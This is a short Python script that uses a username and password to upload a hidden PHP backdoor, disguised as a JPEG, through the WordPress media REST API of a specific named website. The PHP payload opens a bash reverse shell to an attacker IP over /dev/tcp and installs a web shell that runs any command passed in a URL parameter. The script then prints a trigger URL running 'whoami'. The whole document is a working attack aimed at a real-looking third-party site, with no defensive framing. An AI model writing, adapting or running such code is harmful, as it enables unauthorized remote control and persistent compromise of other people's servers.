#!/usr/bin/env python3
"""
Upload reverse shell via REST API
"""

import requests
import base64
import sys

target = "https://www.tysons.co.ke/properties"
username = "esanya"
password = "YOUR_PASSWORD"  # Replace with actual password

# Reverse shell PHP code
shell_code = f'''<?php
// Reverse shell
$ip = "YOUR_IP";
$port = 4444;
system("bash -c 'bash -i >& /dev/tcp/$ip/$port 0>&1'");

// Web shell
if(isset($_GET['cmd'])) {{
    echo "<pre>";
    system($_GET['cmd']);
    echo "</pre>";
}}
?>
'''

# Base64 encode for auth
auth = base64.b64encode(f"{username}:{password}".encode()).decode()

# Upload shell as media
files = {
    'file': ('.backdoor.php', shell_code, 'image/jpeg')
}

response = requests.post(
    f"{target}/wp-json/wp/v2/media",
    headers={
        "Authorization": f"Basic {auth}",
        "Content-Disposition": "attachment; filename=.backdoor.php"
    },
    files=files
)

if response.status_code in [200, 201]:
    data = response.json()
    shell_url = data.get('source_url')
    print(f"[+] Shell uploaded: {shell_url}")
    print(f"[+] Trigger: {shell_url}?cmd=whoami")
else:
    print(f"[-] Upload failed: {response.status_code}")
    print(response.text)
